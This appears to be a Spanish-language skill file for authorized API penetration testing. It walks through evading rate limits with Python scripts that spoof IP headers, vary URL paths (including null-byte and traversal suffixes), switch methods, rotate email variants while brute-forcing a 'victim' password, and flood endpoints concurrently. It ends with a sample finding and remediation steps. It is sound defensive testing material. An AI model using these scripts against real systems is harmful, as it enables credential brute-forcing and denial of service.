---
name: evasion-de-limitacion-de-tasa-en-api
description: Pruebe la limitación de tasa en APIs en busca de vulnerabilidades de evasión utilizando Python (requests/aiohttp) y Burp Suite Turbo Intruder para manipular encabezados (p. ej., suplantación de X-Forwarded-For), IPs, métodos HTTP, versiones de API y codificaciones, mapeando los hallazgos a OWASP API4:2023 Consumo irrestricto de recursos. Úsese al evaluar, bajo autorización escrita, si los límites de tasa pueden eludirse para permitir ataques de fuerza bruta o agotamiento de recursos.
domain: cybersecurity
subdomain: api-security
tags:
- seguridad-de-api
- owasp
- limitacion-de-tasa
- throttling
- fuerza-bruta
- prevencion-dos
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1552.001
- T1027
- T1055
---

# Evasión de limitación de tasa en API

## Cuándo utilizarlo

- Al comprobar si la limitación de tasa de la API puede eludirse para permitir ataques de fuerza bruta en puntos finales de autenticación.
- Al evaluar la eficacia de los controles de estrangulamiento (throttling) de API frente a relleno de credenciales o enumeración de cuentas.
- Al evaluar si los límites de tasa se aplican de manera uniforme en todas las versiones de API, métodos y formatos de codificación.
- Al probar si la limitación de tasa en un API gateway puede evadirse mediante manipulación de encabezados o rotación de IP.
- Al validar que los límites de tasa protejan contra el agotamiento de recursos y condiciones de denegación de servicio.

**No utilizar** sin autorización escrita. Las pruebas de límite de tasa implican enviar altos volúmenes de solicitudes que pueden afectar la disponibilidad del servicio.

## Requisitos previos

- Autorización escrita que especifique los puntos finales objetivo y los volúmenes aceptables de solicitudes.
- Python 3.10+ con las librerías `requests`, `aiohttp` y `asyncio`.
- Burp Suite Professional con la extensión Turbo Intruder para pruebas de alta velocidad.
- `curl` para pruebas manuales de manipulación de encabezados.
- Conocimiento de la infraestructura CDN y WAF del objetivo (Cloudflare, AWS WAF, Akamai).
- Lista de encabezados de evasión de límite de tasa para probar.

## Flujo de trabajo

### Paso 1: Descubrimiento de límites de tasa y línea base

Identifique cómo está implementada la limitación de tasa:

```python
import requests
import time

BASE_URL = "https://target-api.example.com/api/v1"
headers = {"Authorization": "Bearer <token>", "Content-Type": "application/json"}

# Send requests and track rate limit headers
def probe_rate_limit(endpoint, method="GET", count=100):
    results = []
    for i in range(count):
        resp = requests.request(method, f"{BASE_URL}{endpoint}", headers=headers)
        rate_headers = {
            "limit": resp.headers.get("X-RateLimit-Limit") or resp.headers.get("X-Rate-Limit-Limit"),
            "remaining": resp.headers.get("X-RateLimit-Remaining") or resp.headers.get("X-Rate-Limit-Remaining"),
            "reset": resp.headers.get("X-RateLimit-Reset") or resp.headers.get("X-Rate-Limit-Reset"),
            "retry_after": resp.headers.get("Retry-After"),
            "status": resp.status_code
        }
        results.append(rate_headers)
        if resp.status_code == 429:
            print(f"Rate limited at request {i+1}: {rate_headers}")
            return results, i+1
        time.sleep(0.05)  # Small delay to avoid connection issues
    print(f"No rate limit triggered after {count} requests")
    return results, count

# Test key endpoints
login_results, login_threshold = probe_rate_limit("/auth/login", "POST", 200)
api_results, api_threshold = probe_rate_limit("/users/me", "GET", 200)
search_results, search_threshold = probe_rate_limit("/search?q=test", "GET", 200)

print(f"\nRate Limit Summary:")
print(f"  Login: Triggered at request {login_threshold}")
print(f"  API: Triggered at request {api_threshold}")
print(f"  Search: Triggered at request {search_threshold}")
```

### Paso 2: Técnicas de evasión basadas en IP

```python
# Bypass Technique 1: Header-based IP spoofing
IP_SPOOFING_HEADERS = [
    "X-Forwarded-For",
    "X-Real-IP",
    "X-Original-Forwarded-For",
    "X-Originating-IP",
    "X-Remote-IP",
    "X-Remote-Addr",
    "X-Client-IP",
    "X-Host",
    "X-Forwarded-Host",
    "True-Client-IP",
    "Cluster-Client-IP",
    "X-ProxyUser-Ip",
    "Forwarded",
    "CF-Connecting-IP",
    "Fastly-Client-IP",
    "X-Azure-ClientIP",
    "X-Akamai-Client-IP",
]

def test_ip_spoofing_bypass(endpoint, method="POST", body=None):
    """Test if IP spoofing headers bypass rate limiting."""
    # First, trigger the rate limit normally
    for i in range(200):
        resp = requests.request(method, f"{BASE_URL}{endpoint}", headers=headers, json=body)
        if resp.status_code == 429:
            print(f"Rate limit triggered at request {i+1}")
            break

    # Now test each spoofing header
    bypasses_found = []
    for header in IP_SPOOFING_HEADERS:
        spoofed_headers = {**headers, header: f"10.0.{i%256}.{(i*7)%256}"}
        resp = requests.request(method, f"{BASE_URL}{endpoint}", headers=spoofed_headers, json=body)
        if resp.status_code != 429:
            bypasses_found.append(header)
            print(f"[BYPASS] {header} -> {resp.status_code}")

    return bypasses_found

login_body = {"username": "test@example.com", "password": "wrongpassword"}
bypasses = test_ip_spoofing_bypass("/auth/login", "POST", login_body)
```

### Paso 3: Evasión mediante variaciones del punto final

```python
# Bypass Technique 2: URL path variation
def test_path_variation_bypass(base_endpoint, token):
    """Test if path variations bypass rate limit tied to specific endpoint."""
    variations = [
        base_endpoint,                          # /api/v1/auth/login
        base_endpoint + "/",                    # /api/v1/auth/login/
        base_endpoint.upper(),                  # /API/V1/AUTH/LOGIN
        base_endpoint + "?dummy=1",             # /api/v1/auth/login?dummy=1
        base_endpoint + "#fragment",            # /api/v1/auth/login#fragment
        base_endpoint + "%20",                  # /api/v1/auth/login%20
        base_endpoint + "/..",                  # /api/v1/auth/login/..
        base_endpoint.replace("/v1/", "/v2/"),  # /api/v2/auth/login
        base_endpoint + ";",                    # /api/v1/auth/login;
        base_endpoint + "\t",                   # Tab character
        base_endpoint + "%00",                  # Null byte
        base_endpoint + "..;/",                 # Spring path traversal
    ]

    # Trigger rate limit on original endpoint first
    for i in range(200):
        resp = requests.post(f"{BASE_URL}{base_endpoint}",
                           headers={"Authorization": f"Bearer {token}"},
                           json={"username": "test", "password": "wrong"})
        if resp.status_code == 429:
            break

    # Test variations
    for variant in variations:
        try:
            resp = requests.post(f"{BASE_URL}{variant}",
                               headers={"Authorization": f"Bearer {token}"},
                               json={"username": "test", "password": "wrong"})
            if resp.status_code != 429:
                print(f"[BYPASS] Path variation: {variant} -> {resp.status_code}")
        except Exception:
            pass

test_path_variation_bypass("/auth/login", "<token>")
```

### Paso 4: Evasión por método HTTP y Content-Type

```python
# Bypass Technique 3: Method and content-type switching
def test_method_bypass(endpoint, original_body):
    """Test if rate limit is method-specific."""
    methods_to_test = ["POST", "PUT", "PATCH", "GET", "OPTIONS"]

    content_types = [
        "application/json",
        "application/x-www-form-urlencoded",
        "multipart/form-data",
        "text/plain",
        "application/xml",
        "text/xml",
    ]

    # Trigger rate limit with POST + application/json
    for i in range(200):
        resp = requests.post(f"{BASE_URL}{endpoint}",
                           headers={**headers, "Content-Type": "application/json"},
                           json=original_body)
        if resp.status_code == 429:
            break

    # Test other methods
    for method in methods_to_test:
        if method == "POST":
            continue
        resp = requests.request(method, f"{BASE_URL}{endpoint}",
                              headers=headers, json=original_body)
        if resp.status_code not in (429, 405):
            print(f"[BYPASS] Method switch to {method}: {resp.status_code}")

    # Test other content types
    for ct in content_types:
        if ct == "application/json":
            continue
        test_headers = {**headers, "Content-Type": ct}
        if ct == "application/x-www-form-urlencoded":
            data = "&".join(f"{k}={v}" for k, v in original_body.items())
            resp = requests.post(f"{BASE_URL}{endpoint}", headers=test_headers, data=data)
        else:
            resp = requests.post(f"{BASE_URL}{endpoint}", headers=test_headers,
                               data=str(original_body))
        if resp.status_code != 429:
            print(f"[BYPASS] Content-Type {ct}: {resp.status_code}")

test_method_bypass("/auth/login", {"username": "test@example.com", "password": "wrong"})
```

### Paso 5: Técnicas de evasión a nivel de cuenta

```python
# Bypass Technique 4: Rotate identifiers to avoid per-account limits
import string
import random

def test_account_rotation_bypass(login_endpoint, target_password_list):
    """Test if rate limit is per-account, bypassed by rotating usernames."""
    target_email = "victim@example.com"

    # Test 1: Per-account rate limit bypass by rotating the username field
    # with slight variations
    email_variations = [
        target_email,
        target_email.upper(),
        f" {target_email}",
        f"{target_email} ",
        target_email.replace("@", "%40"),
        f"+tag@".join(target_email.split("@")),  # victim+tag@example.com
    ]

    for password in target_password_list[:50]:
        for email_var in email_variations:
            resp = requests.post(f"{BASE_URL}{login_endpoint}",
                               json={"username": email_var, "password": password})
            if resp.status_code == 200:
                print(f"[SUCCESS] Logged in with: {email_var} / {password}")
                return True
            elif resp.status_code == 429:
                print(f"Rate limited on variation: {email_var}")
            # Small delay
            time.sleep(0.1)

    return False

# Bypass Technique 5: Parameter pollution
def test_parameter_pollution_bypass(endpoint):
    """Add extra parameters to make each request appear unique."""
    for i in range(200):
        random_param = ''.join(random.choices(string.ascii_lowercase, k=8))
        resp = requests.post(
            f"{BASE_URL}{endpoint}?{random_param}={i}",
            headers=headers,
            json={"username": "test@example.com", "password": f"attempt_{i}"}
        )
        if resp.status_code == 429:
            print(f"Parameter pollution failed at request {i+1}")
            return False
    print("[BYPASS] Parameter pollution: 200 requests without rate limit")
    return True
```

### Paso 6: Pruebas distribuidas y asíncronas

```python
import asyncio
import aiohttp

async def distributed_rate_limit_test(endpoint, total_requests=1000, concurrency=50):
    """Test rate limiting under concurrent load."""
    results = {"success": 0, "rate_limited": 0, "errors": 0}

    async def make_request(session, request_num):
        try:
            # Rotate X-Forwarded-For per request
            req_headers = {
                **headers,
                "X-Forwarded-For": f"192.168.{request_num % 256}.{(request_num * 3) % 256}"
            }
            async with session.post(
                f"{BASE_URL}{endpoint}",
                headers=req_headers,
                json={"username": "test@example.com", "password": f"attempt_{request_num}"}
            ) as resp:
                if resp.status == 429:
                    results["rate_limited"] += 1
                elif resp.status in (200, 401):
                    results["success"] += 1
                else:
                    results["errors"] += 1
        except Exception:
            results["errors"] += 1

    connector = aiohttp.TCPConnector(limit=concurrency)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [make_request(session, i) for i in range(total_requests)]
        await asyncio.gather(*tasks)

    print(f"\nDistributed Test Results:")
    print(f"  Successful: {results['success']}")
    print(f"  Rate Limited: {results['rate_limited']}")
    print(f"  Errors: {results['errors']}")
    print(f"  Bypass Rate: {results['success']/(results['success']+results['rate_limited'])*100:.1f}%")

# asyncio.run(distributed_rate_limit_test("/auth/login"))
```

## Conceptos clave

| Término | Definición |
|---------|------------|
| **Limitación de tasa (Rate Limiting)** | Control del número de solicitudes que un cliente puede realizar a una API dentro de una ventana de tiempo, normalmente por IP, usuario o clave API. |
| **Consumo irrestricto de recursos** | OWASP API4:2023: APIs que no limitan adecuadamente el tamaño o número de recursos solicitados, permitiendo ataques DoS o de fuerza bruta. |
| **Suplantación de X-Forwarded-For** | Manipulación del encabezado `X-Forwarded-For` para hacer creer al servidor que las solicitudes provienen de distintas direcciones IP y eludir límites por IP. |
| **Relleno de credenciales (Credential Stuffing)** | Inyección automatizada de pares usuario/contraseña robados en puntos finales de inicio de sesión, que requiere evadir límites de tasa para escalar. |
| **Token Bucket** | Algoritmo de limitación de tasa que permite ráfagas de solicitudes hasta el tamaño del cubo, rellenándose a una tasa constante. |
| **Ventana deslizante (Sliding Window)** | Algoritmo que rastrea solicitudes en una ventana móvil de tiempo, más resistente a ataques de ráfaga que las ventanas fijas. |

## Herramientas y sistemas

- **Burp Suite Turbo Intruder**: emisor de solicitudes de alto rendimiento para probar límites de tasa mediante scripts en Python.
- **ffuf**: fuzzer web rápido capaz de probar límites de tasa con frecuencias configurables y manipulación de encabezados.
- **wfuzz**: fuzzer web con soporte para inyección de encabezados, fuzzing de parámetros y técnicas de evasión de límites.
- **Postman Collection Runner**: ejecución automatizada de colecciones con rotación de variables para pruebas de evasión.
- **Gatling/k6**: herramientas de prueba de carga que simulan patrones realistas de tráfico para probar la limitación de tasa en condiciones similares a producción.

## Escenarios comunes

### Escenario: Evaluación de evasión de límite de tasa en API de inicio de sesión

**Contexto**: una API de servicios financieros implementa limitación de tasa en el punto final de inicio de sesión para evitar ataques de fuerza bruta. El equipo de seguridad desea verificar la eficacia de estos controles antes de una auditoría de cumplimiento.

**Enfoque**:
1. Línea base: enviar 100 solicitudes a `POST /api/v1/auth/login`; se limita a la solicitud 10 por minuto por IP.
2. Probar rotación de `X-Forwarded-For`: enviar 100 solicitudes con valores únicos; se elude el límite (todas devuelven 401, no 429).
3. Probar variación de ruta: `/api/v1/auth/login/` (barra final) reinicia el contador del límite de tasa.
4. Probar versionado de API: `/api/v2/auth/login` no tiene limitación de tasa configurada (API fantasma/shadow API).
5. Probar contaminación de parámetros: agregar `?_=<aleatorio>` a cada solicitud elude el límite.
6. Probar solicitudes concurrentes: 50 solicitudes simultáneas desde la misma IP; 45 tienen éxito antes de que se active el límite (condición de carrera en el contador).
7. Determinar que el límite está implementado en el proxy inverso nginx mediante seguimiento solo por IP, confiando en `X-Forwarded-For` sin validación.

**Errores comunes**:
- Enviar demasiadas solicitudes demasiado rápido y causar una denegación de servicio real en el entorno de prueba.
- No probar límites de tasa en restablecimiento de contraseña, verificación MFA y enumeración de cuentas.
- Asumir que el límite aplica globalmente cuando puede ser solo por punto final o por método.
- Pasar por alto condiciones de carrera en los contadores que permiten ráfagas de evasión.
- No probar por separado la limitación de tasa autenticada y no autenticada.

## Formato de salida

```
## Finding: Rate Limiting Bypass via X-Forwarded-For Header Spoofing

**ID**: API-RATE-001
**Severity**: High (CVSS 7.3)
**OWASP API**: API4:2023 - Unrestricted Resource Consumption
**Affected Endpoints**:
  - POST /api/v1/auth/login
  - POST /api/v1/auth/forgot-password
  - POST /api/v1/auth/verify-mfa

**Description**:
The API rate limiting implementation relies on the X-Forwarded-For header
to identify client IP addresses. Since the application sits behind a load
balancer that does not strip or validate this header, an attacker can set
arbitrary X-Forwarded-For values to bypass the 10 requests/minute rate limit
on authentication endpoints.

**Bypass Methods Confirmed**:
1. X-Forwarded-For rotation: 1000 login attempts in 60 seconds (vs 10 limit)
2. Trailing slash path variation: /auth/login/ treated as separate endpoint
3. API v2 endpoint: No rate limiting configured
4. Race condition: 50 concurrent requests, 45 succeed before counter updates

**Impact**:
An attacker can perform unlimited brute force attacks against any user
account, bypassing the rate limit designed to prevent credential stuffing.
At 1000 attempts per minute, a 6-digit PIN can be brute-forced in under
17 minutes.

**Remediation**:
1. Configure the load balancer to set X-Forwarded-For and strip client-provided values
2. Implement rate limiting at the application layer using authenticated user ID, not just IP
3. Normalize URL paths before applying rate limit rules (strip trailing slashes, enforce lowercase)
4. Apply rate limits consistently across all API versions and content types
5. Use atomic rate limit counters (Redis INCR) to prevent race conditions
6. Implement progressive delays (exponential backoff) in addition to hard limits
```
